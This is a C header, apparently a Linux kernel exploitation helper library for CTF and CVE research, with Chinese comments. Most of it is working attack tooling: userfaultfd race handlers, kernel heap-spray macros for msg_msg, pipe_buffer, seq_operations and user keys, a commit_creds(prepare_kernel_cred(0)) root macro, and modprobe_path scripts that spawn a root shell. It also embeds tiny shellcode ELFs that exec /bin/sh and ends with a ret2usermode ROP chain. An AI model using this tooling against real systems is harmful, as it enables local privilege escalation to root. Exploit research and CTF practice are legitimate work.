/**
 * @file pwn.h
 * @author roderick (roderickchan@foxmail.com)
 * @brief https://github.com/RoderickChan/CVE-ANALYZE/blob/main/pwn.h
 * @version 0.1
 * @date 2022-11-30
 *
 * @copyright Copyright (c) 2022

默认配置如下：
#define LOG_ENABLE 1            // 打印日志
#define DEBUG 0                 // 打印函数日志

#define USERFAULT_ENABLE 1      // 编译userfault处理相关代码
#define MSG_MSG_ENABLE 1        // 编译msg_msg相关的函数
#define USER_KEY_ENABLE 1       // 编译user_key_payload相关的函数
#define MODPROBE_ENABLE 1       // 编译modprobe_path相关的函数
#define ROOMT_ME_ENABLE 0       // 不编译root_me相关代码
#define ASSEMBLY_INTEL 0        // 不使用intel汇编，开启时需要加上编译参数 -masm=intel

#define G_BUFFER 1              // 使用G_BUFFER
#define USERFAULT_CONTROL 1     // 使用全局变量控制userfaultfd
 */

#define _GNU_SOURCE
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include <stdint.h>
#include <string.h>
#include <fcntl.h>
#include <stdarg.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <poll.h>
#include <assert.h>
#include <syscall.h>
#include <pthread.h>
#include <linux/fs.h>
#include <linux/fuse.h>
#include <linux/sched.h>
#include <linux/if_ether.h>
#include <linux/userfaultfd.h>
#include <sys/shm.h>
#include <sys/msg.h>
#include <sys/ipc.h>
#include <sys/ioctl.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <ctype.h>

// 控制调试信息，设置为0时，会关闭本文件里面函数内的日志
// 如果要关闭日志，请设置LOG_ENABLE为0
#ifndef DEBUG
#define DEBUG 0
#endif

// 是否使用G_BNUFFER
#ifndef G_BUFFER
#define G_BUFFER 1
#endif

// 是否使用USERFAULT_CONTROL，控制userfault，使用前需要将g_process_userfault_running置为1
#ifndef USERFAULT_CONTROL
#define USERFAULT_CONTROL 1
#endif

// 设置为1时，编译root_me相关代码
#ifndef ROOMT_ME_ENABLE
#define ROOMT_ME_ENABLE 0
#endif

// 设置为1时，编译userfault处理相关代码
#ifndef USERFAULT_ENABLE
#define USERFAULT_ENABLE 1
#endif

// 设置为0的时候，关闭所有日志输出
#ifndef LOG_ENABLE
#define LOG_ENABLE 1
#endif

// 设置为0的时候, 不编译modprobe相关的函数
#ifndef MODPROBE_ENABLE
#define MODPROBE_ENABLE 1
#endif

// 设置为0的时候, 不编译msg_msg相关的函数
#ifndef MSG_MSG_ENABLE
#define MSG_MSG_ENABLE 1
#endif

// 设置为0的时候, 不编译user_key_payload相关的函数
#ifndef USER_KEY_ENABLE
#define USER_KEY_ENABLE 1
#endif

// 设置为0的时候, 不编译read_ldt/write_ldt相关的函数
#ifndef LDT_ENABLE
#define LDT_ENABLE 1
#endif

// ASSEMBLY_INTEL，设置为1时，使用intel风格汇编
#ifndef ASSEMBLY_INTEL
#define ASSEMBLY_INTEL 0
#endif

#if G_BUFFER
size_t *g_buffer;
#endif

// G_BUFFER_SIZE
#ifndef G_BUFFER_SIZE
#define G_BUFFER_SIZE 0x100000
#endif

// PAGE_SIZE
#ifndef PAGE_SIZE
#define PAGE_SIZE 0x1000
#endif

// 设置为1时，根据g_process_userfault_running来控制userfault的运行
#if USERFAULT_CONTROL
ssize_t g_process_userfault_running;
#endif

#if ROOMT_ME_ENABLE
#define ROOTME_ELF_32 "\x7f\x45\x4c\x46\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00" \
                      "\x00\x00\x02\x00\x03\x00\x01\x00\x00\x00\x54\x80\x04\x08" \
                      "\x34\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x34\x00" \
                      "\x20\x00\x01\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00" \
                      "\x00\x00\x00\x00\x00\x80\x04\x08\x00\x80\x04\x08\x6c\x00" \
                      "\x00\x00\x6c\x00\x00\x00\x05\x00\x00\x00\x00\x10\x00\x00" \
                      "\xb0\xa4\xcd\x80\xb8\x2f\x73\x68\x00\x50\xb8\x2f\x62\x69" \
                      "\x6e\x50\x54\x5b\x31\xc0\xb0\x0b\xcd\x80"

#define ROOTME_ELF_64 "\x7f\x45\x4c\x46\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00" \
                      "\x00\x00\x02\x00\x3e\x00\x01\x00\x00\x00\x78\x80\x04\x08" \
                      "\x00\x00\x00\x00\x40\x00\x00\x00\x00\x00\x00\x00\x00\x00" \
                      "\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x40\x00\x38\x00" \
                      "\x01\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x05\x00" \
                      "\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x80\x04\x08" \
                      "\x00\x00\x00\x00\x00\x80\x04\x08\x00\x00\x00\x00\x8f\x00" \
                      "\x00\x00\x00\x00\x00\x00\x8f\x00\x00\x00\x00\x00\x00\x00" \
                      "\x00\x10\x00\x00\x00\x00\x00\x00\xb0\x75\x0f\x05\x48\xb8" \
                      "\x2f\x62\x69\x6e\x2f\x73\x68\x00\x50\x54\x5f\x31\xc0\xb0" \
                      "\x3b\x0f\x05"
#define ROOTME_ELF_32_LEN 108

#define ROOTME_ELF_64_LEN 143

void write_rootme32(const char *rootme_path)
{
    int fd = open(rootme_path, O_RDWR | O_CREAT, S_IEXEC | S_IXGRP | S_IXOTH);
    if (fd < 0)
    {
        error("write_rootme32 error!");
    }
    write(fd, ROOTME_ELF_32, ROOTME_ELF_32_LEN);
    close(fd);
}

void write_rootme64(const char *rootme_path)
{
    int fd = open(rootme_path, O_RDWR | O_CREAT, S_IEXEC | S_IXGRP | S_IXOTH);
    if (fd < 0)
    {
        error("write_rootme64 error!");
    }
    write(fd, ROOTME_ELF_64, ROOTME_ELF_64_LEN);
    close(fd);
}

#endif

// data
size_t g_user_cs, g_user_ss, g_user_sp, g_user_eflags;
size_t g_prepare_kernel_cred_addr, g_commit_creds_addr;
size_t g_vmlinux_base_addr, g_heapbase_addr;
size_t g_r15, g_r14, g_r13, g_r12, g_rbp, g_rbx, g_r11, g_r10, g_r9, g_r8, g_rdx, g_rcx, g_rax, g_rsi, g_rdi;

/*
extern size_t g_user_cs, g_user_ss, g_user_sp, g_user_eflags;
extern size_t g_prepare_kernel_cred_addr, g_commit_creds_addr;
extern size_t g_vmlinux_base_addr, g_heapbase_addr;
extern size_t *g_buffer;
extern size_t g_r15, g_r14, g_r13, g_r12, g_rbp, g_rbx, g_r11, g_r10, g_r9, g_r8, g_rdx, g_rcx, g_rax, g_rsi, g_rdi;
extern ssize_t g_process_userfault_running;
extern msg_buf g_msg_buf;
*/

//===================================struct================================
typedef struct
{
    long type;
    char text[0x3000];
} msg_buf;

typedef struct
{
    uint64_t m_list_next;
    uint64_t m_list_prev;
    uint64_t m_type;
    uint64_t m_ts;
    uint64_t next;
    uint64_t security;
    char data[];
} msg_msg;

typedef struct
{
    uint64_t next;
    char data[];
} msg_msgseg;

typedef struct
{
    uint64_t page;
    uint32_t offset;
    uint32_t len;
    uint64_t ops;
    uint32_t flags;
    uint32_t pad;
    uint64_t private;
} pipe_buffer;

typedef struct
{
    uint64_t confirm;
    uint64_t release;
    uint64_t try_steal;
    uint64_t get;
} pipe_buf_operations;

typedef struct
{
    uint64_t start;
    uint64_t stop;
    uint64_t next;
    uint64_t show;
} seq_operations;

#define RAW_VMLINUX_BASE_ADDR 0xffffffff81000000
#define __GADGETS_OFFSET (g_vmlinux_base_addr - RAW_VMLINUX_BASE_ADDR)
#define GET_GADGET_REAL_ADDR(x) (x + __GADGETS_OFFSET)

void __attribute__((constructor)) initial()
{
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    setbuf(stderr, 0);
#if G_BUFFER
    g_buffer = (size_t *)calloc(G_BUFFER_SIZE, 1);
#endif
}

#if G_BUFFER
void __attribute__((destructor)) finish()
{
    free(g_buffer);
}

void clear_buffer(int c)
{
    if (g_buffer)
    {
        memset(g_buffer, c, G_BUFFER_SIZE);
    }
}
#endif

//===========================================LOG====================================

#if LOG_ENABLE
void _info(const char *fmt, ...)
{
    va_list arg;
    int done;
    char s[0x1000] = {0};
    va_start(arg, fmt);
    done = vsprintf(s, fmt, arg);
    va_end(arg);
    printf("\033[40;33mINFO\033[0m %s\r\n", s);
}

#define info(fmt, args...)                      \
do                                              \
    {                                           \
        printf("[%s:%d] ", __FILE__, __LINE__); \
        _info(fmt, ##args);                     \
    } while(0);

#else
#define info(fmt, args...)
#endif

#if LOG_ENABLE
void _success(const char *fmt, ...)
{
    va_list arg;
    int done;
    char s[0x1000] = {0};
    va_start(arg, fmt);
    done = vsprintf(s, fmt, arg);
    va_end(arg);
    printf("\033[40;32mOJBK\033[0m %s\r\n", s);
}

#define success(fmt, args...)                   \
do                                              \
    {                                           \
        printf("[%s:%d] ", __FILE__, __LINE__); \
        _success(fmt, ##args);                  \
    } while(0);

#else
#define success(fmt, args...)
#endif

#if LOG_ENABLE
void _fail(const char *fmt, ...)
{
    va_list arg;
    int done;
    char s[0x800] = {0};
    char buf[0x1000] = {0};
    va_start(arg, fmt);
    done = vsprintf(s, fmt, arg);
    va_end(arg);
    sprintf(buf, "\033[40;31mFAIL\033[0m %s error msg", s);
    perror(buf);
}

#define fail(fmt, args...)                      \
do \
    {                                           \
        printf("[%s:%d] ", __FILE__, __LINE__); \
        _fail(fmt, ##args);                     \
    } while(0);

#else
#define fail(fmt, args...)
#endif

#if LOG_ENABLE
void _warn(const char *fmt, ...)
{
    va_list arg;
    int done;
    char s[0x1000] = {0};
    va_start(arg, fmt);
    done = vsprintf(s, fmt, arg);
    va_end(arg);
    printf("\033[40;34mWARN\033[0m %s\r\n", s);
}

#define warn(fmt, args...)                      \
do \
    {                                           \
        printf("[%s:%d] ", __FILE__, __LINE__); \
        _warn(fmt, ##args);                     \
    } while(0);

#else
#define warn(fmt, args...)
#endif

#if LOG_ENABLE
void _error(const char *fmt, ...)
{
    va_list arg;
    int done;
    char s[0x800] = {0};
    char buf[0x1000] = {0};
    va_start(arg, fmt);
    done = vsprintf(s, fmt, arg);
    va_end(arg);
    sprintf(buf, "\033[40;31mERROR\033[0m %s errno msg", s);
    perror(buf);
    exit(-1);
}

#define error(fmt, args...)                     \
do \
    {                                           \
        printf("[%s:%d] ", __FILE__, __LINE__); \
        _error(fmt, ##args);                    \
    } while(0);

#else

#define error(fmt, args...) exit(-1)

#endif

#if LOG_ENABLE
#define leak(s, addr) \
    info("%s address ===> 0x%lx", s, addr)

#else
#define leak(s, addr)
#endif

#if LOG_ENABLE
void show_addr_u64(void *addr, size_t size)
{
    if (size < 8)
    {
        error("size is too small, must be 8 at least!");
    }
    printf("\r\n===============show adddress info for [%p]===============\r\n\r\n", addr);
    size = (size / 8) * 8;
    char *s = (char *)addr;
    for (; s < ((char *)addr) + size; s += 8)
    {
        printf("0x%016lx: 0x%016lx", (size_t)s, *(size_t *)s);
        s += 8;
        if (s < ((char *)addr) + size)
        {
            printf("\t0x%016lx\r\n", *(size_t *)s);
        }
    }
    printf("\r\n===============show adddress info for [%p]===============\r\n\r\n", addr);
}
#else
void show_addr_u64(void *addr, size_t size)
{
    return;
}
#endif

#if LOG_ENABLE
void show_addr_u32(void *addr, size_t size)
{
    if (size < 4)
    {
        error("size is too small, must be 4 at least!");
    }
    printf("\r\n===============show adddress info for [%p]===============\r\n\r\n", addr);
    size = (size / 4) * 4;
    char *s = (char *)addr;
    for (; s < ((char *)addr) + size; s += 4)
    {
        printf("0x%08lx: 0x%08lx", (size_t)s, *(uint32_t *)s);
        s += 4;
        if (s < ((char *)addr) + size)
        {
            printf("\t0x%08lx\r\n", *(uint32_t *)s);
        }
    }
    printf("\r\n===============show adddress info for [%p]===============\r\n\r\n", addr);
}
#else
void show_addr_u32(void *addr, size_t size)
{
    return;
}
#endif

#if LOG_ENABLE
void hexdump(void *addr, size_t len)
{
    len &= ~0xf;
    char buf[256];
    int printf_len;
    char *tmp;
    for (size_t i = 0; i < len / 0x10; i++)
    {
        memset(buf, 0, 256);
        printf_len = 0;

        tmp = (char *)addr + i * 0x10;
        printf_len = sprintf(&buf[printf_len], "+%04x %p: ", i * 0x10, tmp);
        for (size_t j = 0; j < 0x10; j++)
        {
            printf_len += sprintf(&buf[printf_len], "%02x ", (uint8_t)tmp[j]);
        }

        printf_len += sprintf(&buf[printf_len], "| ");
        for (size_t j = 0; j < 0x10; j++)
        {
            char _c = tmp[j];
            if (!isprint(_c))
            {
                _c = '.';
            }
            printf_len += sprintf(&buf[printf_len], "%c", _c);
        }

        puts(buf);
    }
}
#else
#define hexdump(addr, len)
#endif

//=====================================userfaultfd======================
#if USERFAULT_ENABLE
struct UserfaultHandlerArg
{
    size_t uffd;
    void (*func)(void *, void *);
    void *func_args;
};

pthread_t register_userfault(void *fault_page, void *(*handler)(void *), void (*func)(void *, void *), void *func_args)
{
    pthread_t thr;
    struct uffdio_api ua;
    struct uffdio_register ur;
    size_t uffd = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
    ua.api = UFFD_API;
    ua.features = 0;
    if (ioctl(uffd, UFFDIO_API, &ua) == -1)
        error("register_userfault: ioctl-UFFDIO_API");

    ur.range.start = (unsigned long)fault_page; //我们要监视的区域
    ur.range.len = PAGE_SIZE;
    ur.mode = UFFDIO_REGISTER_MODE_MISSING;
    if (ioctl(uffd, UFFDIO_REGISTER, &ur) == -1) //注册缺页错误处理，当发生缺页时，程序会阻塞，此时，我们在另一个线程里操作
        error("register_userfault: ioctl-UFFDIO_REGISTER");
    //开一个线程，接收错误的信号，然后处理
    struct UserfaultHandlerArg *args = (struct UserfaultHandlerArg *)malloc(sizeof(struct UserfaultHandlerArg));
    args->uffd = uffd;
    args->func = func;
    args->func_args = func_args;
    int s = pthread_create(&thr, NULL, handler, (void *)args);
    if (s != 0)
        error("register_userfault: pthread_create");
    return thr;
}

void *userfaultfd_stuck_handler(void *arg)
{
    struct UserfaultHandlerArg *args = (struct UserfaultHandlerArg *)arg;

    struct uffd_msg msg;
    size_t uffd = args->uffd;
    int nready;
    struct pollfd pollfd;
    pollfd.fd = uffd;
    pollfd.events = POLLIN;
    nready = poll(&pollfd, 1, -1);
#if DEBUG
    info("userfaultfd_stuck_handler: start to process userfault.");
#endif
    if (nready != 1)
    {
        error("userfaultfd_stuck_handler: wrong poll return val");
    }
    nready = read(uffd, &msg, sizeof(msg));
    if (nready <= 0)
    {
        error("userfaultfd_stuck_handler: msg err");
    }

    char *page = (char *)mmap(NULL, PAGE_SIZE, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page == MAP_FAILED)
    {
        error("userfaultfd_stuck_handler: mmap err");
    }
    struct uffdio_copy uc;
    // init page
    memset(page, 0, sizeof(page));
#if USERFAULT_CONTROL
    // wait for handler
    while (!g_process_userfault_running)
    {
        sleep(1);
#if DEBUG
        warn("wait...process_userfault_running is not ok!");
#endif
    }
#endif
    // handler
    if (args->func)
    {
        args->func(page, args->func_args);
    }
    else
    { // copy
        memcpy(page, args->func_args, PAGE_SIZE);
    }

    uc.src = (unsigned long)page;
    uc.dst = (unsigned long)msg.arg.pagefault.address & ~(PAGE_SIZE - 1);
    uc.len = PAGE_SIZE;
    uc.mode = 0;
    uc.copy = 0;
    ioctl(uffd, UFFDIO_COPY, &uc);
#if DEBUG
    info("userfaultfd_stuck_handler: stuck handler done!");
#endif

    return NULL;
}
#endif

//=============================msg_msg=========================================
#if MSG_MSG_ENABLE

#define MSG_COPY 040000 /* copy (not remove) all queue messages */

msg_buf g_msg_buf;

#define set_g_msg(tt, cc) \
    g_msg_buf.type = tt;  \
    memset(g_msg_buf.text, cc, 0x3000)

int make_queue(key_t key, int msgflg)
{
    int result;
    if ((result = msgget(key, msgflg)) < 0)
    {
        error("msgget error!");
    }
    return result;
}

#define get_msg_qid() make_queue(IPC_PRIVATE, 0666 | IPC_CREAT)

// int qid = make_queue(IPC_PRIVATE, 0666|IPC_CREAT);
//  send_msg(qid, msg_msg_, 0x20+0x1000-0x30-0x8, 0);
void send_msg(int msqid, void *msgp, size_t msgsz, int msgflg)
{
    if (msgsnd(msqid, msgp, msgsz, msgflg) < 0)
    {
        error("msgsnd error!");
    }
    return;
}

// recv_msg(qid, g_buffer, 0x400-0x30, 1, 0)
void recv_msg(int msqid, void *msgp, size_t msgsz, long msgtyp, int msgflg)
{
    ssize_t result;
    result = msgrcv(msqid, msgp, msgsz, msgtyp, msgflg);
    if (result < 0)
    {
        error("msgrcv error!");
    }
}

void recv_msg_copy(int msqid, void *msgp, size_t msgsz, long number)
{
    ssize_t result;
    result = msgrcv(msqid, msgp, msgsz, number, MSG_COPY | IPC_NOWAIT);
    if (result < 0)
    {
        error("msgrcv error!");
    }
}

ssize_t send_msg_no_exit(int msqid, void *msgp, size_t msgsz, int msgflg)
{
    int res = msgsnd(msqid, msgp, msgsz, msgflg);
    return res;
}

// recv_msg(qid, g_buffer, 0x400-0x30, 1, 0)
ssize_t recv_msg_no_exit(int msqid, void *msgp, size_t msgsz, long msgtyp, int msgflg)
{
    ssize_t result;
    result = msgrcv(msqid, msgp, msgsz, msgtyp, msgflg);
    return result;
}

ssize_t recv_msg_copy_no_exit(int msqid, void *msgp, size_t msgsz, long number)
{
    ssize_t result;
    result = msgrcv(msqid, msgp, msgsz, number, MSG_COPY | IPC_NOWAIT);
    return result;
}

// test if MSG_COPY enabled!
#define test_msg_copy()                          \
    {                                            \
        int qid = get_msg_qid();                 \
        g_msg_buf.type = 1ul;                    \
        send_msg(qid, &g_msg_buf, 0x10, 0);      \
        recv_msg_copy(qid, &g_msg_buf, 0x10, 0); \
        success("test_msg_copy pass!");          \
    }

#endif

//=============================user_key_payload================================
#if USER_KEY_ENABLE
long add_user_key(void *desc, void *payload, size_t payload_len)
{
    long keyfd = syscall(SYS_add_key, "user", desc, payload, payload_len, -2);
    if (keyfd < 0)
    {
        error("add_user_key!");
    }
    return keyfd;
}

// len must be equal to the data_len
long read_user_key(long keyfd, void *buf, size_t len)
{
    long res = syscall(SYS_keyctl, 11, keyfd, buf, len, 0);
    if (res < 0)
    {
        error("read_user_key!");
    }
    return res;
}

// leave a kernel text address at rcu.func
long revoke_user_key(long keyfd)
{
    long res = syscall(SYS_keyctl, 3, keyfd, 0, 0, 0);
    if (res < 0)
    {
        error("revoke_user_key!");
    }
    return res;
}

#endif

//============================modprobe_path=====================================
#if MODPROBE_ENABLE
void prepare_for_modprobe_path(const char *modprobe_path)
{
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    char buf[0x400] = {0};
    sprintf(buf, "echo '#!/bin/sh\nsetsid cttyhack setuidgid 0 /bin/sh\nchmod 777 /flag\n' > %s", modprobe_path);
    system(buf);
    sprintf(buf, "chmod +x %s", modprobe_path);
    system(buf);
    system("chmod +x /tmp/dummy");
}

/*
    There's a binary: rootme, and now to
        chown root:root rootme
        chmod 4777 rootme
*/
void prepare_for_modprobe_path2(const char *modprobe_path, const char *rootme_path)
{
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    char buf[0x400] = {0};
    sprintf(buf, "echo '#!/bin/sh\nchown root:root %s\nchmod 4777 %s\n' > %s", rootme_path, rootme_path, modprobe_path);
    system(buf);
    sprintf(buf, "chmod +x %s", modprobe_path);
    system(buf);
    system("chmod +x /tmp/dummy");
}
#endif

//====================================other==================================

#define EIGHT_a 0x6161616161616161ul
#define EIGHT_b 0x6262626262626262ul
#define EIGHT_c 0x6363636363636363ul
#define EIGHT_d 0x6464646464646464ul
#define EIGHT_e 0x6565656565656565ul
#define EIGHT_f 0x6666666666666666ul
#define EIGHT_g 0x6767676767676767ul
#define EIGHT_h 0x6868686868686868ul
#define EIGHT_i 0x6969696969696969ul
#define EIGHT_j 0x6a6a6a6a6a6a6a6aul
#define EIGHT_k 0x6b6b6b6b6b6b6b6bul
#define EIGHT_l 0x6c6c6c6c6c6c6c6cul
#define EIGHT_m 0x6d6d6d6d6d6d6d6dul
#define EIGHT_n 0x6e6e6e6e6e6e6e6eul

// 用宏实现函数重载
#define __MARCO_HELPER2(_1, _2, macro_name, ...) macro_name
#define __MARCO_HELPER3(_1, _2, _3, macro_name, ...) macro_name

#define __SET_KERNEL_BASE_OFFSET(addr, offset)                  \
    (addr - offset);                                            \
    g_vmlinux_base_addr = addr - offset;                        \
    if (g_vmlinux_base_addr & 0xffffful)                        \
        error("wrong kernel base: 0x%lx", g_vmlinux_base_addr); \
    leak("linux kernel base", g_vmlinux_base_addr)

#define __SET_KERNEL_BASE_NO_OFFSET(addr) __SET_KERNEL_BASE_OFFSET(addr, 0)

#define SET_KERNEL_BASE_LOG(...) __MARCO_HELPER2(__VA_ARGS__, __SET_KERNEL_BASE_OFFSET, __SET_KERNEL_BASE_NO_OFFSET, ...)(__VA_ARGS__)

#define SET_HEAP_BASE_LOG(addr)                    \
    (addr & 0xfffffffff0000000ul);                 \
    g_heapbase_addr = addr & 0xfffffffff0000000ul; \
    leak("heap base", addr & 0xfffffffff0000000ul)

#if ASSEMBLY_INTEL
// gcc xxxx -masm=intel
#define save_status()         \
    asm(                      \
        "mov g_user_cs, cs;"  \
        "mov g_user_ss, ss;"  \
        "mov g_user_sp, rsp;" \
        "pushf;"              \
        "pop g_user_eflags;")

#else
// at&t flavor assembly
#define save_status()                                                            \
    asm(                                                                         \
        "movq %%cs, %0\n"                                                        \
        "movq %%ss, %1\n"                                                        \
        "movq %%rsp, %3\n"                                                       \
        "pushfq\n"                                                               \
        "popq %2\n"                                                              \
        : "=r"(g_user_cs), "=r"(g_user_ss), "=r"(g_user_eflags), "=r"(g_user_sp) \
        :                                                                        \
        : "memory")

#endif

#define __bindcpu_inner(whichcpu)                          \
    cpu_set_t set;                                         \
    CPU_ZERO(&set);                                        \
    CPU_SET(whichcpu, &set);                               \
    if (sched_setaffinity(0, sizeof(cpu_set_t), &set) < 0) \
    error("setaffinity")

#define __bindcpu __bindcpu_inner(0)
#define __bindcpu0 __bindcpu_inner(0)
#define __bindcpu1 __bindcpu_inner(1)
#define __bindcpu2 __bindcpu_inner(2)
#define __bindcpu3 __bindcpu_inner(3)

#define bindcpu(x) __bindcpu##x

#define set_root_uid()                                                      \
    if (!g_prepare_kernel_cred_addr || !g_commit_creds_addr)                \
    {                                                                       \
        error("set prepare_kernel_cred_addr and commit_creds_addr first!"); \
    }                                                                       \
    char *(*pkc)(int) = g_prepare_kernel_cred_addr;                         \
    void (*cc)(char *) = g_commit_creds_addr;                               \
    (*cc)((*pkc)(0))

#define __get_mmap_prop(addr, len, prop) mmap((void *)addr, len, prop, 0x22, -1, 0)

#define __get_mmap_rwx(addr, len) __get_mmap_prop(addr, len, 7)

#define __get_mmap_rw(addr, len) __get_mmap_prop(addr, len, 3)

#define __get_mmap_rwx_len(len) __get_mmap_rwx(0, len)

#define __get_mmap_rw_len(len) __get_mmap_rw(0, len)

#define get_mmap_rw(...) __MARCO_HELPER3(__VA_ARGS__, __get_mmap_prop, __get_mmap_rw, __get_mmap_rw_len, ...)(__VA_ARGS__)
#define get_mmap_rwx(...) __MARCO_HELPER3(__VA_ARGS__, __get_mmap_prop, __get_mmap_rwx, __get_mmap_rwx_len, ...)(__VA_ARGS__)

#define __stop_inner(x)                       \
    if (x)                                    \
        info("Press any key to continue..."); \
    if (x)                                    \
    getchar()

#define __stop __stop_inner(1)
#define __stop0 __stop_inner(0)
#define __stop1 __stop_inner(1)

#define stop(x) __stop##x

#define S(x) stop(x)

#define s(x) stop(x)

#define FOR(x) for (unsigned int i = 0; i < x; ++i)

// seq_fds: for example, int seq_fds[100]
// num: 100
#define spray_seq_operations(seq_fds, num)                 \
    FOR(num)                                               \
    {                                                      \
        seq_fds[i] = open("/proc/self/stat", O_RDONLY);    \
        if (seq_fds[i] < 0)                                \
        {                                                  \
            error("spray_seq_operations error, i: %d", i); \
        }                                                  \
    }

// seq_fds: for example, int seq_fds[100]
// num: 100
#define free_seq_operations(seq_fds, num) \
    FOR(num)                              \
    {                                     \
        close(seq_fds[i]);                \
    }

// pipe_fds: for example, int pipe_fds[100][2]
// num: 100
// pipefd[1] refers to the write end of the pipe, pipefd[0] refers to the read end of the pipe.
#define spray_pipe_buf(pipe_fds, num)                \
    FOR(num)                                         \
    {                                                \
        int res = pipe(pipe_fds[i]);                 \
        if (res < 0)                                 \
        {                                            \
            error("spray_pipe_buf error, i: %d", i); \
        }                                            \
    }

// pipe_fds: for example, int pipe_fds[100][2]
// num: 100
#define free_pipe_buf(pipe_fds, num) \
    FOR(num)                         \
    {                                \
        close(pipe_fds[i][0]);       \
        close(pipe_fds[i][1]);       \
    }

// socketpair_fds: for example, int sk_fds[100][2]
// num: 100
// read / write
// kmalloc-1024: 1024-320
#define spray_sk_buf(socketpair_fds, num)                                 \
    FOR(num)                                                              \
    {                                                                     \
        int res = socketpair(AF_UNIX, SOCK_STREAM, 0, socketpair_fds[i]); \
        if (res < 0)                                                      \
        {                                                                 \
            error("spray_sk_buf error, i: %d", i);                        \
        }                                                                 \
    }

/*
================================0. command============================
cpio:
    cpio -ivdm < rootfs.cpio
    ------------------------------------------------------------------
    cd ./rootfs
    find . | cpio -o --format=newc > ../rootfs.cpio

init:
    cat /proc/kallsyms > /tmp/kallsyms # 导出所有符号
    lsmod > /tmp/modules # 获取模块基地址

other:
    cat /sys/module/模块名称/sections/.text # 查看ko模块text地址
    cat /sys/module/模块名称/sections/.bss # 查看ko模块bss地址
    cat /sys/module/模块名称/sections/.data # 查看ko模块data地址

    grep startup_64 /tmp/kallsyms # 获取kernel基地址

    p /x &(*(struct task_struct *)0).cred # 获取cred的偏移


===========================================================================

================================1. start.sh====================================
#!/bin/bash
set -ex

rm -rf ./rootfs/exp*
gcc -o ./rootfs/exp exp.c -w -static -O0 -lpthread
# musl-gcc -o ./rootfs/exp exp.c -w -static -O0 -lpthread -idirafter /usr/include/ -idirafter /usr/include/x86_64-linux-gnu/

cd ./rootfs
find . | cpio -o --format=newc > ../rootfs.cpio
cd ..
gzip -f rootfs.cpio

mv rootfs.cpio.gz rootfs.cpio

qemu-system-x86_64 \
    -m 128M \
    -kernel ./bzImage \
    -initrd ./rootfs.cpio \
    -monitor /dev/null \
    -append "root=/dev/ram console=ttyS0 oops=panic quiet panic=1 kaslr" \
    -cpu kvm64,+smep,+smap\
    -netdev user,id=t0, -device e1000,netdev=t0,id=nic0 \
    -nographic \
    -no-reboot \
    -s

===========================================================================

================================2. debug_gef.sh============================
#!/bin/bash
gdb-multiarch ./vmlinux \
    -ex "gef-remote --qemu-user 127.0.0.1 1234" \
    -ex "add-symbol-file ./vmlinux 0xffffffff81000000" \
    -ex "add-symbol-file ./test.ko 0xffffffffc0002000"
===========================================================================

================================3. debug_pwndbg.sh=========================
#!/bin/bash
gdb-multiarch ./vmlinux \
    -ex "target remote 127.0.0.1:1234" \
    -ex "add-symbol-file ./vmlinux 0xffffffff81000000" \
    -ex "add-symbol-file ./test.ko 0xffffffffc0002000"
===========================================================================

================================4. gadgets=========================
swapgs_restore_regs_and_return_to_usermode+XXX:
    mov        rdi, cr3
    or         rdi, 0x1000
    mov        cr3, rdi
    pop        rax
    pop        rdi
    swapgs
    iretq

ROPChain:
    swapgs_restore_regs_and_return_to_usermode+XXX // mov rdi, rsp;mov rsp, qword ptr gs:[0x6004]; push qword ptr [rdi + 0x30];......
    0 // padding
    0 // padding
    get_shell_func_address
    user_cs
    user_rflags
    user_sp
    user_ss
===========================================================================

*/